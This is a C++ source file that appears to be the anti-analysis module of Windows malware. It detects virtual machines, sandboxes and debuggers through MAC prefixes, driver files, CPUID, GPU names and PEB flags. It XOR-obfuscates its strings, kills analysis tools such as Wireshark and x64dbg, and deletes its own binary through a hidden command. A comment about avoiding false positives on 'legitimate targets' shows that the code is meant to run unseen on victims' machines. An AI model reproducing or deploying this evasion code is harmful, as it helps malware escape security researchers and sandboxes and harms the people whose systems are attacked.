#include "anti_analysis.h"
#include "utils.h"
#include "config.h"
#include <windows.h>
#include <iostream>
#include <vector>
#include <iphlpapi.h>
#include <shlwapi.h>
#include <intrin.h>
#include <tlhelp32.h>
#include <wincrypt.h>
#include <wininet.h>
#include <winternl.h>
#include <psapi.h>
#include <algorithm>
#include <cctype>

#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "crypt32.lib")

namespace anti_analysis {

// String obfuscation helper (simplified version of XS from qw.cpp)
static constexpr unsigned char CMD_OBF_KEY[25] = {
    0x4B, 0x59, 0x4E, 0x49, 0x58, 0x5F, 0x44, 0x52,
    0x4F, 0x50, 0xA3, 0x7F, 0x2D, 0x1C, 0x8B, 0x4F,
    0xC2, 0x91, 0x3E, 0x6D, 0xF4, 0x82, 0x55, 0x19, 0x07
};

template <size_t N> struct XS25 {
    char data[N];
    constexpr XS25(const char (&str)[N]) : data{} {
        for (size_t i = 0; i < N; ++i)
            data[i] = (i < N - 1) ? (char)((unsigned char)str[i] ^ CMD_OBF_KEY[i % 25]) : '\0';
    }
    void decrypt() {
        for (size_t i = 0; i < N - 1; ++i)
            data[i] = (char)((unsigned char)data[i] ^ CMD_OBF_KEY[i % 25]);
    }
};

#define XS(s)                                                                  \
    ([]() -> char * {                                                            \
        static XS25<sizeof(s)> _xs(s);                                             \
        static bool _d = false;                                                    \
        if (!_d) { _xs.decrypt(); _d = true; }                                     \
        return _xs.data;                                                           \
    }())

// Helper function to convert string to lowercase
static std::string to_lower_str(const std::string& str) {
    std::string result = str;
    std::transform(result.begin(), result.end(), result.begin(),
                   [](unsigned char c) { return std::tolower(c); });
    return result;
}

// Check for common VM MAC addresses
bool check_vm_mac() {
    IP_ADAPTER_INFO adapter_info[16];
    DWORD dwBufLen = sizeof(adapter_info);
    
    if (GetAdaptersInfo(adapter_info, &dwBufLen) == NO_ERROR) {
        PIP_ADAPTER_INFO pAdapterInfo = adapter_info;
        while (pAdapterInfo) {
            // Known VM MAC prefixes
            if (pAdapterInfo->Address[0] == 0x08 && pAdapterInfo->Address[1] == 0x00 && pAdapterInfo->Address[2] == 0x27) return true; // VirtualBox
            if (pAdapterInfo->Address[0] == 0x00 && pAdapterInfo->Address[1] == 0x0C && pAdapterInfo->Address[2] == 0x29) return true; // VMWare
            if (pAdapterInfo->Address[0] == 0x00 && pAdapterInfo->Address[1] == 0x50 && pAdapterInfo->Address[2] == 0x56) return true; // VMWare
            if (pAdapterInfo->Address[0] == 0x00 && pAdapterInfo->Address[1] == 0x05 && pAdapterInfo->Address[2] == 0x69) return true; // VMWare
            if (pAdapterInfo->Address[0] == 0x00 && pAdapterInfo->Address[1] == 0x1C && pAdapterInfo->Address[2] == 0x42) return true; // Parallels
            if (pAdapterInfo->Address[0] == 0x00 && pAdapterInfo->Address[1] == 0x16 && pAdapterInfo->Address[2] == 0x3E) return true; // Xen/Hyper-V
            pAdapterInfo = pAdapterInfo->Next;
        }
    }
    return false;
}

// Check for VM specific files/drivers
bool check_vm_files() {
    std::vector<std::string> vm_files = {
        "C:\\windows\\System32\\Drivers\\VBoxMouse.sys",
        "C:\\windows\\System32\\Drivers\\VBoxGuest.sys",
        "C:\\windows\\System32\\Drivers\\VBoxSF.sys",
        "C:\\windows\\System32\\Drivers\\VBoxVideo.sys",
        "C:\\windows\\System32\\vboxdisp.dll",
        "C:\\windows\\System32\\vboxhook.dll",
        "C:\\windows\\System32\\vboxmrxnp.dll",
        "C:\\windows\\System32\\vboxogl.dll",
        "C:\\windows\\System32\\Drivers\\vmmouse.sys",
        "C:\\windows\\System32\\Drivers\\vmusb.sys",
        "C:\\windows\\System32\\Drivers\\vmmemctl.sys",
        "C:\\windows\\System32\\Drivers\\vmx86.sys",
        "C:\\windows\\System32\\Drivers\\vmhgfs.sys"
    };

    for (const auto& file : vm_files) {
        if (PathFileExistsA(file.c_str())) return true;
    }
    return false;
}

// Check for analysis processes
bool check_vm_processes() {
    std::vector<std::string> tools = {
        "x64dbg.exe", "x32dbg.exe", "wireshark.exe", "fiddler.exe", 
        "processhacker.exe", "procexp.exe", "idag.exe", "idag64.exe",
        "ollydbg.exe", "vmtoolsd.exe", "vboxtray.exe", "vmsrvc.exe"
    };

    for (const auto& tool : tools) {
        if (utils::kill_process(tool)) return true;
    }
    return false;
}

// Check for sandbox environment
bool check_sandbox() {
    // Check for common sandbox username
    char username[256];
    DWORD username_len = sizeof(username);
    if (GetUserNameA(username, &username_len)) {
        std::string user = utils::to_lower(username);
        if (user == "sandbox" || user == "virus" || user == "malware" || user == "vmware" || user == "vbox") return true;
    }
    return false;
}

void print_anti_vm_debug(const std::string& msg) {
    if (config::ENABLE_ANTI_VM_DEBUG) {
        std::cout << "[ANTI-VM] " << msg << std::endl;
    }
}

bool is_analysis_detected() {
#ifdef _DEBUG
    return false; // Skip checks in debug mode
#endif

    // 1. Hardware-based checks (Highest Priority)
    if (check_gpu()) { print_anti_vm_debug("Failed: check_gpu"); return true; }
    if (check_cpu()) { print_anti_vm_debug("Failed: check_cpu"); return true; }
    if (check_ram()) { print_anti_vm_debug("Failed: check_ram"); return true; }
    if (check_disk()) { print_anti_vm_debug("Failed: check_disk"); return true; }
    if (check_xeon_cpu()) { print_anti_vm_debug("Failed: check_xeon_cpu"); return true; }

    // 2. Environment and Identity checks
    if (check_vm_mac()) { print_anti_vm_debug("Failed: check_vm_mac"); return true; }
    if (check_vm_files()) { print_anti_vm_debug("Failed: check_vm_files"); return true; }
    if (check_sandbox()) { print_anti_vm_debug("Failed: check_sandbox"); return true; }
    if (check_vm_mac_extended()) { print_anti_vm_debug("Failed: check_vm_mac_extended"); return true; }
    if (check_cpuid_vendor()) { print_anti_vm_debug("Failed: check_cpuid_vendor"); return true; }
    
    // 3. Analysis tool and Debugger checks
    if (check_vm_processes()) { print_anti_vm_debug("Failed: check_vm_processes"); return true; } // Killing analysis tools
    if (check_debugger()) { print_anti_vm_debug("Failed: check_debugger"); return true; }
    if (check_analysis_tools()) { print_anti_vm_debug("Failed: check_analysis_tools"); return true; }
    if (check_hw_breakpoints()) { print_anti_vm_debug("Failed: check_hw_breakpoints"); return true; }
    
    // 4. OS Specifics
    if (check_os_version()) { print_anti_vm_debug("Failed: check_os_version"); return true; }

    print_anti_vm_debug("Passed all Anti-VM checks.");
    return false;
}

void self_destruct() {
    char path[MAX_PATH];
    GetModuleFileNameA(NULL, path, MAX_PATH);
    
    std::string cmd = "cmd.exe /c timeout /t 3 & del \"" + std::string(path) + "\"";
    WinExec(cmd.c_str(), SW_HIDE);
    exit(0);
}

// ============================================================================
// Advanced anti-debug and anti-VM checks from qw.cpp (adapted)
// ============================================================================

bool check_debugger() {
    // IsDebuggerPresent
    if (IsDebuggerPresent())
        return true;

    // Check PEB BeingDebugged flag
    DWORD ntg = 0;
#ifdef _WIN64
    ntg = *(DWORD*)((BYTE*)__readgsqword(0x60) + 0xBC);
#else
    ntg = *(DWORD*)((BYTE*)__readfsdword(0x30) + 0x68);
#endif
    if (ntg & 0x70)
        return true;

    // NtQueryInformationProcess for debug port and debug object
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll) {
        typedef NTSTATUS(NTAPI* fnNtQueryInformationProcess)(HANDLE, int, PVOID, ULONG, PULONG);
        auto pNtQueryInformationProcess = (fnNtQueryInformationProcess)GetProcAddress(hNtdll, "NtQueryInformationProcess");
        if (pNtQueryInformationProcess) {
            ULONG_PTR dbgPort = 0;
            if (pNtQueryInformationProcess(GetCurrentProcess(), 7, &dbgPort, sizeof(dbgPort), NULL) == 0 && dbgPort != 0)
                return true;

            HANDLE dbgObj = NULL;
            if (pNtQueryInformationProcess(GetCurrentProcess(), 0x1E, &dbgObj, sizeof(dbgObj), NULL) == 0 && dbgObj != NULL)
                return true;

            DWORD dbgFlags = 1;
            if (pNtQueryInformationProcess(GetCurrentProcess(), 0x1F, &dbgFlags, sizeof(dbgFlags), NULL) == 0 && dbgFlags == 0)
                return true;
        }
    }

    // OutputDebugString timing check
    DWORD t1 = GetTickCount();
    OutputDebugStringA(XS("test"));
    if ((GetTickCount() - t1) > 10)
        return true;

    return false;
}

bool check_analysis_tools() {
    const char* procs[] = {
        XS("x64dbg.exe"), XS("x32dbg.exe"), XS("ollydbg.exe"),
        XS("ida.exe"), XS("ida64.exe"), XS("idaq.exe"), XS("idaq64.exe"),
        XS("windbg.exe"), XS("immunitydebugger.exe"), XS("radare2.exe"),
        XS("r2.exe"), XS("procmon.exe"), XS("procexp.exe"),
        XS("processhacker.exe"), XS("wireshark.exe"), XS("fiddler.exe"),
        XS("dumpcap.exe"), XS("pestudio.exe"), XS("die.exe"),
        XS("lordpe.exe"), XS("pe-bear.exe"), XS("cff explorer.exe"),
        XS("dnspy.exe"), XS("de4dot.exe"), XS("ilspy.exe"),
        XS("apimonitor.exe"), XS("httpdebugger.exe"), XS("ghidra.exe"),
        XS("binaryninja.exe"), XS("cheatengine-x86_64.exe"), XS("cheatengine.exe"),
        XS("hiew32.exe"), XS("hiew.exe"), XS("resourcehacker.exe")
    };

    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE)
        return false;

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    bool found = false;

    if (Process32First(hSnap, &pe)) {
        do {
            char lower[MAX_PATH];
            strncpy(lower, pe.szExeFile, MAX_PATH - 1);
            lower[MAX_PATH - 1] = '\0';
            _strlwr(lower);
            for (auto* p : procs) {
                if (strcmp(lower, p) == 0) {
                    found = true;
                    break;
                }
            }
            if (found)
                break;
        } while (Process32Next(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return found;
}

bool check_hw_breakpoints() {
    CONTEXT ctx = {};
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (GetThreadContext(GetCurrentThread(), &ctx)) {
        if (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3)
            return true;
    }
    return false;
}

bool check_cpu() {
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    return (si.dwNumberOfProcessors < 2);
}

bool check_ram() {
    MEMORYSTATUSEX mem;
    mem.dwLength = sizeof(mem);
    if (GlobalMemoryStatusEx(&mem)) {
        double gb = mem.ullTotalPhys / (1024.0 * 1024.0 * 1024.0);
        return (gb < 6.0);
    }
    return false;
}

bool check_disk() {
    ULARGE_INTEGER fr, tot, totfr;
    if (!GetDiskFreeSpaceExA(XS("C:\\"), &fr, &tot, &totfr))
        return true;
    double gb = tot.QuadPart / (1024.0 * 1024.0 * 1024.0);
    return (gb < 100.0);
}

bool check_cpuid_vendor() {
    int cpuInfo[4] = {};
    __cpuid(cpuInfo, 0x40000000);
    char vendor[13] = {};
    memcpy(vendor, &cpuInfo[1], 4);
    memcpy(vendor + 4, &cpuInfo[2], 4);
    memcpy(vendor + 8, &cpuInfo[3], 4);
    vendor[12] = '\0';

    // NOTE: "Microsoft Hv" removed — Windows 11 VBS/Core Isolation sets this
    // on real physical hardware, causing false positives on legitimate targets.
    const char* vm_vendors[] = {
        XS("KVMKVMKVM"),
        XS("VMwareVMware"), XS("VBoxVBoxVBox"),
        XS("XenVMMXenVMM"), XS("prl hyperv  "),
        XS("TCGTCGTCGTCG")
    };
    for (auto* v : vm_vendors) {
        if (strncmp(vendor, v, strlen(v)) == 0)
            return true;
    }
    return false;
}

bool check_vm_mac_extended() {
    IP_ADAPTER_INFO adapters[16];
    DWORD sz = sizeof(adapters);
    if (GetAdaptersInfo(adapters, &sz) != ERROR_SUCCESS)
        return false;

    const unsigned char vm_prefixes[][3] = {
        {0x00, 0x05, 0x69}, {0x00, 0x0C, 0x29}, {0x00, 0x50, 0x56},
        {0x08, 0x00, 0x27}, {0x0A, 0x00, 0x27}, {0x00, 0x15, 0x5D},
        {0x00, 0x16, 0x3E}, {0x52, 0x54, 0x00}
    };

    PIP_ADAPTER_INFO pAdp = adapters;
    while (pAdp) {
        for (size_t i = 0; i < sizeof(vm_prefixes) / sizeof(vm_prefixes[0]); i++) {
            if (pAdp->AddressLength >= 3 && pAdp->Address[0] == vm_prefixes[i][0] &&
                pAdp->Address[1] == vm_prefixes[i][1] &&
                pAdp->Address[2] == vm_prefixes[i][2]) {
                return true;
            }
        }
        pAdp = pAdp->Next;
    }
    return false;
}


bool check_xeon_cpu() {
    int cpuInfo[4] = { 0 };
    char brand[49] = { 0 };
    for (int i = 0; i < 3; i++) {
        __cpuid(cpuInfo, 0x80000002 + i);
        memcpy(brand + i * 16, cpuInfo, 16);
    }
    char lower[49] = { 0 };
    for (int i = 0; i < 48; i++) {
        lower[i] = (char)tolower((unsigned char)brand[i]);
    }
    // Xeon/EPYC = server sandbox, Broadwell = KVM default CPU model
    if (strstr(lower, XS("xeon")) || strstr(lower, XS("epyc")) ||
        strstr(lower, XS("opteron")) || strstr(lower, XS("broadwell"))) {
        return true;
    }
    return false;
}

bool check_gpu() {
    DISPLAY_DEVICEA dd = {};
    dd.cb = sizeof(dd);
    bool foundDisplay = false;
    int i = 0;

    while (EnumDisplayDevicesA(NULL, i, &dd, 0)) {
        foundDisplay = true;
        char lower[130];
        strncpy(lower, dd.DeviceString, sizeof(lower) - 1);
        lower[sizeof(lower) - 1] = '\0';
        _strlwr(lower);

        const char* bl[] = {
            XS("microsoft basic"),
            XS("standard vga"),
            XS("vmware"),
            XS("virtualbox"),
            XS("vbox"),
            XS("qemu"),
            XS("parallels"),
            XS("microsoft hyper-v video"),
            XS("standard vga graphics adapter"),
            XS("amd (ati) firepro m5950"),
            XS("aspeed graphics family"),
            XS("microsoft basic display adapter")
        };
        for (auto* b : bl) {
            if (strstr(lower, b)) {
                return true;
            }
        }
        i++;
    }

    if (!foundDisplay) {
        return true;
    }

    return false;
}

bool check_os_version() {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return true;

    typedef LONG(NTAPI* fnRtlGetVersion)(PRTL_OSVERSIONINFOEXW);
    auto pRtlGetVersion = (fnRtlGetVersion)GetProcAddress(hNtdll, "RtlGetVersion");
    if (!pRtlGetVersion) return true;

    RTL_OSVERSIONINFOEXW osvi = {};
    osvi.dwOSVersionInfoSize = sizeof(osvi);
    if (pRtlGetVersion(&osvi) != 0) return true;

    // Windows 10 = Major 10, Build >= 10240
    if (osvi.dwMajorVersion < 10) return true;
    return false;
}

} // namespace anti_analysis
